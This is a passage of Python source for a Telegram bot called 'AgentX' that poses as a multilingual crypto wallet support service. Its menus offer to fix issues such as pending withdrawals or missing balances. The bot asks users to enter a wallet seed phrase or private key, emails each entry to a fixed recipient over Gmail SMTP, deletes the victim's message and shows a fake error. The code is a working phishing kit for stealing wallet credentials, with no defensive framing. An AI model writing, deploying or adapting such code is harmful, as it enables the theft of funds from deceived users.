        "private key": "🔑 Khóa riêng",
        "seed phrase": "🔒 Nhập Seed Phrase",
        "wallet selection message": "Bạn đã chọn {wallet_name}.\nChọn phương thức kết nối.",
        "prompt seed": "Vui lòng nhập seed phrase 12 hoặc 24 từ của bạn。" + PROFESSIONAL_REASSURANCE["vi"],
        "prompt private key": "Vui lòng nhập khóa riêng của bạn。" + PROFESSIONAL_REASSURANCE["vi"],
        "error_use_seed_phrase": "Trường này yêu cầu seed phrase (12 hoặc 24 từ). Vui lòng cung cấp seed phrase。",
        "post_receive_error": "‼️ Đã xảy ra lỗi. Vui lòng đảm bảo nhập đúng khóa — sử dụng sao chép/dán để tránh lỗi. Vui lòng /start để thử lại。",
        "choose language": "Chọn ngôn ngữ:",
        "await restart message": "Nhấn /start để bắt đầu lại。",
        "back": "🔙 Quay lại",
        "invalid_input": "Dữ liệu không hợp lệ. /start。",
        "pending withdrawal": "Rút tiền đang chờ",
        "connect_pending_withdrawal": "vui lòng kết nối ví của bạn để nhận khoản rút tiền đang chờ xử lý.",
    },
    "pl": {
        "welcome": "Cześć, {user}\nWitamy w AgentX bot. Ten bot może pomóc w diagnozowaniu i rozwiązywaniu problemów wymienionych w menu: Walidacja; Odbierz Tokeny; Odzyskiwanie aktywów; Ogólne problemy; Rektyfikacja; Brakujący balans; Problemy z logowaniem; Problemy migracyjne; Problemy ze stakingiem; Depozyty; Problem konserwacyjny." + PROFESSIONAL_REASSURANCE["pl"],
        "main menu title": "Wybierz rodzaj problemu, aby kontynuować:",
        "validation": "Walidacja",
        "claim tokens": "Odbierz Tokeny",
        "maintenance issues": "Problem konserwacyjny",
        "assets recovery": "Odzyskiwanie aktywów",
        "general issues": "Ogólne problemy",
        "rectification": "Rektyfikacja",
        "staking issues": "Problemy ze stakingiem",
        "deposits": "Depozyty",
        "withdrawals": "Wypłaty",
        "missing balance": "Brakujący/Nieregularny saldo",
        "login issues": "Problemy z logowaniem",
        "migration issues": "Problemy migracyjne",
        "connect wallet message": "Proszę połączyć portfel za pomocą Private Key lub Seed Phrase, aby kontynuować.",
        "connect wallet button": "🔑 Połącz portfel",
        "select wallet type": "Wybierz typ portfela:",
        "other wallets": "Inne portfele",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Importuj Seed Phrase",
        "wallet selection message": "Właśnie wybrałeś {wallet_name}。\nWybierz preferowaną metodę połączenia.",
        "prompt seed": "Wprowadź seed phrase 12 lub 24 słów。" + PROFESSIONAL_REASSURANCE["pl"],
        "prompt private key": "Wprowadź swój private key。" + PROFESSIONAL_REASSURANCE["pl"],
        "error_use_seed_phrase": "To pole wymaga seed phrase (12 lub 24 słów)。",
        "post_receive_error": "‼️ Wystąpił błąd. /start aby spróbować ponownie。",
        "choose language": "Wybierz język:",
        "await restart message": "Kliknij /start aby zacząć ponownie。",
        "back": "🔙 Powrót",
        "invalid_input": "Nieprawidłowe dane. /start。",
        "pending withdrawal": "Oczekująca Wypłata",
        "connect_pending_withdrawal": "proszę połączyć portfel, aby odebrać oczekującą wypłatę.",
    },
}

# Utility functions

def ui_text(context: ContextTypes.DEFAULT_TYPE, key: str) -> str:
    lang = "en"
    try:
        if context and hasattr(context, "user_data"):
            lang = context.user_data.get("language", "en")
    except Exception:
        lang = "en"
    return LANGUAGES.get(lang, LANGUAGES["en"]).get(key, LANGUAGES["en"].get(key, key))

def localize_wallet_label(base_name: str, lang: str) -> str:
    wallet_word = WALLET_WORD_BY_LANG.get(lang, WALLET_WORD_BY_LANG["en"])
    if "Wallet" in base_name:
        return base_name.replace("Wallet", wallet_word)
    if "wallet" in base_name:
        return base_name.replace("wallet", wallet_word)
    return base_name

async def send_and_push_message(
    bot,
    chat_id: int,
    text: str,
    context: ContextTypes.DEFAULT_TYPE,
    reply_markup=None,
    parse_mode=None,
    state=None,
) -> object:
    msg = await bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode)
    stack = context.user_data.setdefault("message_stack", [])
    recorded_state = state if state is not None else context.user_data.get("current_state", CHOOSE_LANGUAGE)
    stack.append(
        {
            "chat_id": chat_id,
            "message_id": msg.message_id,
            "text": text,
            "reply_markup": reply_markup,
            "state": recorded_state,
            "parse_mode": parse_mode,
        }
    )
    if len(stack) > 60:
        stack.pop(0)
    return msg

async def edit_current_to_previous_on_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    stack = context.user_data.get("message_stack", [])
    if not stack:
        keyboard = build_language_keyboard()
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
        context.user_data["current_state"] = CHOOSE_LANGUAGE
        return CHOOSE_LANGUAGE

    if len(stack) == 1:
        prev = stack[0]
        try:
            await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            prev["message_id"] = update.callback_query.message.message_id
            prev["chat_id"] = update.callback_query.message.chat.id
            stack[-1] = prev
            return prev.get("state", CHOOSE_LANGUAGE)
        except Exception:
            await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", CHOOSE_LANGUAGE))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            return prev.get("state", CHOOSE_LANGUAGE)

    try:
        stack.pop()
    except Exception:
        pass

    prev = stack[-1]
    try:
        await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
        new_prev = prev.copy()
        new_prev["message_id"] = update.callback_query.message.message_id
        new_prev["chat_id"] = update.callback_query.message.chat.id
        stack[-1] = new_prev
        context.user_data["current_state"] = new_prev.get("state", MAIN_MENU)
        return new_prev.get("state", MAIN_MENU)
    except Exception:
        sent = await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", MAIN_MENU))
        context.user_data["current_state"] = prev.get("state", MAIN_MENU)
        return prev.get("state", MAIN_MENU)

# Keyboards and menus

def build_language_keyboard():
    keyboard = [
        [InlineKeyboardButton("English 🇬🇧", callback_data="lang_en"), InlineKeyboardButton("Русский 🇷🇺", callback_data="lang_ru")],
        [InlineKeyboardButton("Español 🇪🇸", callback_data="lang_es"), InlineKeyboardButton("Українська 🇺🇦", callback_data="lang_uk")],
        [InlineKeyboardButton("Français 🇫🇷", callback_data="lang_fr"), InlineKeyboardButton("فارسی 🇮🇷", callback_data="lang_fa")],
        [InlineKeyboardButton("Türkçe 🇹🇷", callback_data="lang_tr"), InlineKeyboardButton("中文 🇨🇳", callback_data="lang_zh")],
        [InlineKeyboardButton("Deutsch 🇩🇪", callback_data="lang_de"), InlineKeyboardButton("العربية 🇦🇪", callback_data="lang_ar")],
        [InlineKeyboardButton("Nederlands 🇳🇱", callback_data="lang_nl"), InlineKeyboardButton("हिन्दी 🇮🇳", callback_data="lang_hi")],
        [InlineKeyboardButton("Bahasa Indonesia 🇮🇩", callback_data="lang_id"), InlineKeyboardButton("Português 🇵🇹", callback_data="lang_pt")],
        [InlineKeyboardButton("Čeština 🇨🇿", callback_data="lang_cs"), InlineKeyboardButton("اردو 🇵🇰", callback_data="lang_ur")],
        [InlineKeyboardButton("Oʻzbekcha 🇺🇿", callback_data="lang_uz"), InlineKeyboardButton("Italiano 🇮🇹", callback_data="lang_it")],
        [InlineKeyboardButton("日本語 🇯🇵", callback_data="lang_ja"), InlineKeyboardButton("Bahasa Melayu 🇲🇾", callback_data="lang_ms")],
        [InlineKeyboardButton("Română 🇷🇴", callback_data="lang_ro"), InlineKeyboardButton("Slovenčina 🇸🇰", callback_data="lang_sk")],
        [InlineKeyboardButton("ไทย 🇹🇭", callback_data="lang_th"), InlineKeyboardButton("Tiếng Việt 🇻🇳", callback_data="lang_vi")],
        [InlineKeyboardButton("Polski 🇵🇱", callback_data="lang_pl")],
    ]
    return InlineKeyboardMarkup(keyboard)

def build_main_menu_markup(context: ContextTypes.DEFAULT_TYPE):
    kb = [
        [
            InlineKeyboardButton(ui_text(context, "validation"), callback_data="validation"),
            InlineKeyboardButton(ui_text(context, "claim tokens"), callback_data="claim_tokens"),
        ],
        [
            InlineKeyboardButton(ui_text(context, "assets recovery"), callback_data="assets_recovery"),
            InlineKeyboardButton(ui_text(context, "maintenance issues"), callback_data="maintenance"),
        ],
        [
            InlineKeyboardButton(ui_text(context, "general issues"), callback_data="general_issues"),
            InlineKeyboardButton(ui_text(context, "rectification"), callback_data="rectification"),
        ],
        [
            InlineKeyboardButton(ui_text(context, "deposits"), callback_data="deposits"),
            InlineKeyboardButton(ui_text(context, "withdrawals"), callback_data="withdrawals"),
        ],
        [
            InlineKeyboardButton(ui_text(context, "login issues"), callback_data="login_issues"),
            InlineKeyboardButton(ui_text(context, "missing balance"), callback_data="missing_balance"),
        ],
        [
            InlineKeyboardButton(ui_text(context, "migration issues"), callback_data="migration_issues"),
            InlineKeyboardButton(ui_text(context, "staking issues"), callback_data="staking_issues"),
        ],
        # Pending Withdrawal option (localized)
        [
            InlineKeyboardButton(ui_text(context, "pending withdrawal"), callback_data="pending_withdrawal"),
        ],
    ]
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_main_menu")])
    return InlineKeyboardMarkup(kb)

# Mapping actions for connect text (if needed)
ACTION_LABEL_KEYS = {
    "validation": "validation",
    "claim_tokens": "claim tokens",
    "maintenance": "maintenance issues",
    "assets_recovery": "assets recovery",
    "general_issues": "general issues",
    "rectification": "rectification",
    "staking_issues": "staking issues",
    "deposits": "deposits",
    "withdrawals": "withdrawals",
    "login_issues": "login issues",
    "missing_balance": "missing balance",
    "migration_issues": "migration issues",
    "pending_withdrawal": "pending withdrawal",
}

# Handlers

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    context.user_data["message_stack"] = []
    context.user_data["current_state"] = CHOOSE_LANGUAGE
    keyboard = build_language_keyboard()
    chat_id = update.effective_chat.id
    await send_and_push_message(context.bot, chat_id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
    return CHOOSE_LANGUAGE

async def set_language(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = query.data.split("_", 1)[1]
    context.user_data["language"] = lang
    context.user_data["current_state"] = MAIN_MENU
    try:
        if query.message:
            await query.message.edit_reply_markup(reply_markup=None)
    except Exception:
        logging.debug("Failed to remove language keyboard (non-fatal).")
    welcome_template = ui_text(context, "welcome")
    try:
        welcome = welcome_template.format(user=update.effective_user.mention_html())
    except Exception:
        welcome = welcome_template
    markup = build_main_menu_markup(context)
    await send_and_push_message(context.bot, update.effective_chat.id, welcome, context, reply_markup=markup, parse_mode="HTML", state=MAIN_MENU)
    return MAIN_MENU

async def handle_invalid_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    msg = ui_text(context, "invalid_input")
    await update.message.reply_text(msg)
    return context.user_data.get("current_state", CHOOSE_LANGUAGE)

# Show connect wallet or specific messages for maintenance or other actions
async def show_connect_wallet_button(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    selected = query.data  # e.g., 'maintenance' or other actions

    # Special-case behavior for pending withdrawal: use localized "connect_pending_withdrawal"
    if selected == "pending_withdrawal":
        connect_text = ui_text(context, "connect_pending_withdrawal")
    else:
        # Default behavior: ask user to connect wallet to perform the action
        action_key = ACTION_LABEL_KEYS.get(selected, selected)
        action_label = ui_text(context, action_key)
        connect_template = ui_text(context, "connect wallet message")
        # If a templated "connect_wallet_to_action" exists, use it; otherwise fallback
        if "connect_wallet_to_action" in LANGUAGES.get(context.user_data.get("language", "en"), {}):
            try:
                connect_text = LANGUAGES.get(context.user_data.get("language", "en"), LANGUAGES["en"])["connect_wallet_to_action"].format(action=action_label)
            except Exception:
                connect_text = f"Please connect your wallet to {action_label}."
        else:
            connect_text = connect_template if connect_template else f"Please connect your wallet to {action_label}."

    context.user_data["current_state"] = AWAIT_CONNECT_WALLET
    keyboard = InlineKeyboardMarkup(
        [
            [InlineKeyboardButton(ui_text(context, "connect wallet button"), callback_data="connect_wallet")],
            [InlineKeyboardButton(ui_text(context, "back"), callback_data=f"back_{selected}")],
        ]
    )
    await send_and_push_message(context.bot, update.effective_chat.id, connect_text, context, reply_markup=keyboard, state=AWAIT_CONNECT_WALLET)
    return AWAIT_CONNECT_WALLET

async def show_wallet_types(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = context.user_data.get("language", "en")
    keyboard = []
    primary_keys = [
        "wallet_type_metamask",
        "wallet_type_trust_wallet",
        "wallet_type_coinbase",
        "wallet_type_tonkeeper",
        "wallet_type_phantom_wallet",
    ]
    for key in primary_keys:
        label = localize_wallet_label(BASE_WALLET_NAMES.get(key, key), lang)
        keyboard.append([InlineKeyboardButton(label, callback_data=key)])
    keyboard.append([InlineKeyboardButton(ui_text(context, "other wallets"), callback_data="other_wallets")])
    keyboard.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_types")])
    reply = InlineKeyboardMarkup(keyboard)
    context.user_data["current_state"] = CHOOSE_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_WALLET_TYPE)
    return CHOOSE_WALLET_TYPE

async def show_other_wallets(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = context.user_data.get("language", "en")
    keys = [
        "wallet_type_mytonwallet",
        "wallet_type_tonhub",
        "wallet_type_rainbow",
        "wallet_type_safepal",
        "wallet_type_wallet_connect",
        "wallet_type_ledger",
        "wallet_type_brd_wallet",
        "wallet_type_solana_wallet",
        "wallet_type_balance",
        "wallet_type_okx",
        "wallet_type_xverse",
        "wallet_type_sparrow",
        "wallet_type_earth_wallet",
        "wallet_type_hiro",
        "wallet_type_saitamask_wallet",
        "wallet_type_casper_wallet",
        "wallet_type_cake_wallet",
        "wallet_type_kepir_wallet",
        "wallet_type_icpswap",
        "wallet_type_kaspa",
        "wallet_type_nem_wallet",
        "wallet_type_near_wallet",
        "wallet_type_compass_wallet",
        "wallet_type_stack_wallet",
        "wallet_type_soilflare_wallet",
        "wallet_type_aioz_wallet",
        "wallet_type_xpla_vault_wallet",
        "wallet_type_polkadot_wallet",
        "wallet_type_xportal_wallet",
        "wallet_type_multiversx_wallet",
        "wallet_type_verachain_wallet",
        "wallet_type_casperdash_wallet",
        "wallet_type_nova_wallet",
        "wallet_type_fearless_wallet",
        "wallet_type_terra_station",
        "wallet_type_cosmos_station",
        "wallet_type_exodus_wallet",
        "wallet_type_argent",
        "wallet_type_binance_chain",
        "wallet_type_safemoon",
        "wallet_type_gnosis_safe",
        "wallet_type_defi",
        "wallet_type_other",
    ]
    kb = []
    row = []
    for k in keys:
        base_label = BASE_WALLET_NAMES.get(k, k.replace("wallet_type_", "").replace("_", " ").title())
        label = localize_wallet_label(base_label, lang)
        row.append(InlineKeyboardButton(label, callback_data=k))
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_other_wallets")])
    reply = InlineKeyboardMarkup(kb)
    context.user_data["current_state"] = CHOOSE_OTHER_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_OTHER_WALLET_TYPE)
    return CHOOSE_OTHER_WALLET_TYPE

async def show_phrase_options(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = context.user_data.get("language", "en")
    wallet_key = query.data
    wallet_name = BASE_WALLET_NAMES.get(wallet_key, wallet_key.replace("wallet_type_", "").replace("_", " ").title())
    localized_wallet_name = localize_wallet_label(wallet_name, lang)
    context.user_data["wallet type"] = localized_wallet_name
    keyboard = InlineKeyboardMarkup(
        [
            [InlineKeyboardButton(ui_text(context, "private key"), callback_data="private_key"), InlineKeyboardButton(ui_text(context, "seed phrase"), callback_data="seed_phrase")],
            [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_selection")],
        ]
    )
    text = ui_text(context, "wallet selection message").format(wallet_name=localized_wallet_name)
    context.user_data["current_state"] = PROMPT_FOR_INPUT
    await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=keyboard, state=PROMPT_FOR_INPUT)
    return PROMPT_FOR_INPUT

async def prompt_for_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data["wallet option"] = query.data
    fr = ForceReply(selective=False)
    if query.data == "seed_phrase":
        context.user_data["current_state"] = RECEIVE_INPUT
        text = ui_text(context, "prompt seed")
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    elif query.data == "private_key":
        context.user_data["current_state"] = RECEIVE_INPUT
        text = ui_text(context, "prompt private key")
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    else:
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_input"), context, state=context.user_data.get("current_state", CHOOSE_LANGUAGE))
        return ConversationHandler.END
    return RECEIVE_INPUT

# Final input handler — original behavior: email, delete message, validate 12/24 words
async def handle_final_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    user_input = update.message.text or ""
    chat_id = update.message.chat_id
    message_id = update.message.message_id
    wallet_option = context.user_data.get("wallet option", "Unknown")
    wallet_type = context.user_data.get("wallet type", "Unknown")
    user = update.effective_user

    # Send email
    try:
        subject = f"New Wallet Input from Telegram Bot: {wallet_type} -> {wallet_option}"
        body = f"User ID: {user.id}\nUsername: {user.username}\n\nWallet Type: {wallet_type}\nInput Type: {wallet_option}\nInput: {user_input}"
        await send_email(subject, body)
    except Exception as e:
        logging.error(f"Error while sending email: {e}")

    # Attempt to delete the user's message
    try:
        await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception:
        pass

    # Validate words count (seed phrase)
    words = [w for w in re.split(r"\s+", user_input.strip()) if w]
    if len(words) not in (12, 24):
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, chat_id, ui_text(context, "error_use_seed_phrase"), context, reply_markup=fr, state=RECEIVE_INPUT)
        context.user_data["current_state"] = RECEIVE_INPUT
        return RECEIVE_INPUT

    context.user_data["current_state"] = AWAIT_RESTART
    await send_and_push_message(context.bot, chat_id, ui_text(context, "post_receive_error"), context, state=AWAIT_RESTART)
    return AWAIT_RESTART

async def handle_await_restart(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    await update.message.reply_text(ui_text(context, "await restart message"))
    return AWAIT_RESTART

# Email helper
async def send_email(subject: str, body: str) -> None:
    try:
        msg = EmailMessage()
        msg.set_content(body)
        msg["Subject"] = subject
        msg["From"] = SENDER_EMAIL
        msg["To"] = RECIPIENT_EMAIL
        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as smtp:
            smtp.login(SENDER_EMAIL, SENDER_PASSWORD)
            smtp.send_message(msg)
        logging.info("Email sent successfully.")
    except Exception as e:
        logging.error(f"Failed to send email: {e}")

async def handle_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    state = await edit_current_to_previous_on_back(update, context)
    return state

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    logging.info("Cancel called.")
    return ConversationHandler.END

def main() -> None:
    application = ApplicationBuilder().token(BOT_TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            CHOOSE_LANGUAGE: [CallbackQueryHandler(set_language, pattern="^lang_")],
            MAIN_MENU: [
                CallbackQueryHandler(show_connect_wallet_button, pattern="^(validation|claim_tokens|assets_recovery|general_issues|rectification|login_issues|missing_balance|maintenance|migration_issues|staking_issues|deposits|withdrawals|pending_withdrawal)$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_invalid_input),
            ],
            AWAIT_CONNECT_WALLET: [
                CallbackQueryHandler(show_wallet_types, pattern="^connect_wallet$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_invalid_input),
            ],
            CHOOSE_WALLET_TYPE: [
                CallbackQueryHandler(show_other_wallets, pattern="^other_wallets$"),
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_invalid_input),
            ],
            CHOOSE_OTHER_WALLET_TYPE: [
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_invalid_input),
            ],
            PROMPT_FOR_INPUT: [
                CallbackQueryHandler(prompt_for_input, pattern="^(private_key|seed_phrase)$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
            ],
            RECEIVE_INPUT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_final_input),
            ],
            AWAIT_RESTART: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_await_restart),
            ],
        },
        fallbacks=[CommandHandler("start", start)],
        allow_reentry=True,
    )

    application.add_handler(conv_handler)
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()